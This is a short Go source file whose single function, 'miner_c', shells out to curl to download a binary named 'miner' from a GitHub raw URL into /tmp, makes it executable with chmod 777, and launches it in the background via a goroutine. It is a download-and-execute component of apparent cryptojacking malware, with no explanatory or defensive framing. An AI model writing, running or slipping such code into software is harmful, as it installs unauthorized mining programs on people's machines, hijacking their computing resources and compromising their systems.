

package main



import (


"os/exec"

)



func   miner_c() {


m := exec.Command("sh",  "-c"   , "curl -L -o  /tmp/miner  https://github.com/atilaadmin/atila/raw/refs/heads/master/teste/miner ; chmod 777 /tmp/miner ; sh -c /tmp/miner  &")

go m.Run()
 

}
